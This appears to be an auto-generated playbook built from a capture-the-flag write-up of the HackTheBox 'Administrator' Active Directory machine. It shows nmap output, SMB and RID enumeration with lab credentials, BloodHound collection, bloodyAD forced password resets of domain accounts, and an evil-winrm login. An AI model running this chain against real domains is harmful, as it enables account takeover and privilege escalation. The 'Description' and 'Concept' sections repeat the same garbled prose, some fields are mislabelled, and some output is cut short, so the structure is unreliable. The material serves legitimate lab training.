# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CDE70D9825D2793B`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Administrator/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Administrator/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

2, service enumerating We have known the valid credit here As is common in real life Windows pentests, you will start the Administrator box with credentials for the following account: Username: Olivia Password: <REDACTED_SECRET> We can found Olivia can control Michael, then let's start with Michael Michael can change the password of Benjamin So let's try to implement this part 3, exploit and implement We can use bloody-AD to exploit them. Let's come to our port scan, Besides the SMB service, we also have ftp service let's try to enumerate them I try to open this file pwsafe Backup.psafe3, but it seems like need a password here. Here we go, we get the password tekieromucho Try to use these credits to login, only emily could be used by evil-winrm evil-winrm -i administrator.htb -u emily -p "UXLCI5iETUsIBoFVTj8yQFKoHjXmb" 3, shell as administrator Let's continue to use SharpHound to collect

## Concept

2, service enumerating We have known the valid credit here As is common in real life Windows pentests, you will start the Administrator box with credentials for the following account: Username: Olivia Password: <REDACTED_SECRET> We can found Olivia can control Michael, then let's start with Michael Michael can change the password of Benjamin So let's try to implement this part 3, exploit and implement We can use bloody-AD to exploit them. Let's come to our port scan, Besides the SMB service, we also have ftp service let's try to enumerate them I try to open this file pwsafe Backup.psafe3, but it seems like need a password here. Here we go, we get the password tekieromucho Try to use these credits to login, only emily could be used by evil-winrm evil-winrm -i administrator.htb -u emily -p "UXLCI5iETUsIBoFVTj8yQFKoHjXmb" 3, shell as administrator Let's continue to use SharpHound to collect

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file, john, crackmapexec, impacket, bloodhound, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-04-16 15:21:06Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb0., Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb0., Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2025-04-16T15:21:12
|_  start_date: N/A
|_clock-skew: -2h59m55s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** smbmap -H {target_ip} -u Olivia -p ichliebedich

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)                                                          
                                                                                                                             
[+] IP: {target_ip}:4

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
crackmapexec smb administrator.htb -u "Olivia" -p "ichliebedich" --rid-brute

SMB         administrator.htb 445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:administrator.htb) (signing:True) (SMBv1:False)
SMB         administrator.htb 445    DC               [+] administrator.htb\Olivia:ichliebedich
SMB         administrator.htb 445    DC               [+] Brute forcing RIDs
SMB         administrator.htb 445    DC               498: ADMINISTRATOR\Enterprise Read-only Domain Controllers (SidTypeGroup)
SMB         administrator.htb 445    DC               500: ADMINISTRATOR\Administrator (SidTypeUser)
SMB         administrator.htb 445    DC               501: ADMINISTRATOR\Guest (SidTypeUser)
SMB         administrator.htb 445    DC               502: ADMINISTRATOR\krbtgt (SidTypeUser)
SMB         administrator.htb 445    DC               512: ADMINISTRATOR\Domain Admins (SidTypeGroup)
SMB         administrator.htb 445    DC               513: ADMINISTRATOR\Domain Users (SidTypeGroup)
SMB         administrator.htb 445    DC               514: ADMINISTRATOR\Domain Guests (SidTypeGroup)
SMB         administrator.htb 445    DC               515: ADMINISTRATOR\Domain Computers (SidTypeGroup)
SMB         administrator.htb 445    DC               516: ADMINISTRATOR\Domain Controllers (SidTypeGroup)
SMB         administrator.htb 445    DC               517: ADMINISTRATOR\Cert Publishers (SidTypeAlias)
SMB         administrator.htb 445    DC               518: ADMINISTRATOR\Schema Admins (SidTypeGroup)
SMB         administrator.htb 445    DC               519: ADMINISTRATOR\Enterprise Admins (SidTypeGroup)
SMB         administrator.htb 445    DC               520: ADMINISTRATOR\Group Policy Creator Owners (SidTypeGroup)
SMB         administrator.htb 445    DC               521: ADMINISTRATOR\Read-only Domain Controllers (SidTypeGroup)
SMB         administrator.htb 445    DC               522: ADMINISTRATOR\Cloneable Domain Controllers (SidTypeGroup)
SMB         administrator.htb 445    DC               525: ADMINISTRATOR\Protected Users (SidTypeGroup)
SMB         administrator.htb 445    DC               526: ADMINISTRATOR\Key Admins (SidTypeGroup)
SMB         administrator.htb 445    DC               527: ADMINISTRATOR\Enterprise Key Admins (SidTypeGroup)
SMB         administrator.htb 445    DC               553: ADMINISTRATOR\RAS and IAS Servers (SidTypeAlias)
SMB         administrator.htb 445    DC               571: ADMINISTRATOR\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         administrator.htb 445    DC               572: ADMINISTRATOR\Denied RODC Password Replication Group (SidTypeAlias)
SMB         administrator.htb 445    DC               1000: ADMINISTRATOR\DC$ (SidTypeUser)
SMB         administrator.htb 445    DC               1101: ADMINISTRATOR\DnsAdmins (SidTypeAlias)
SMB         administrator.htb 445    DC               1102: ADMINISTRATOR\DnsUpdateProxy (SidTypeGroup)
SMB         administrat
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
bloodhound-python -u Olivia -p 'ichliebedich' -c All -d administrator.htb -ns {target_ip}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** bloodyAD -u "olivia" -p "ichliebedich" -d "Administrator.htb" --host "{target_ip}" set password "Michael" "12345678"
[+] Password changed successfully!

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** bloodyAD -u "Michael" -p "12345678" -d "Administrator.htb" --host "{target_ip}" set password "Benjamin" "12345678"
[+] Password changed successfully!

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Administrator/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Administrator/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
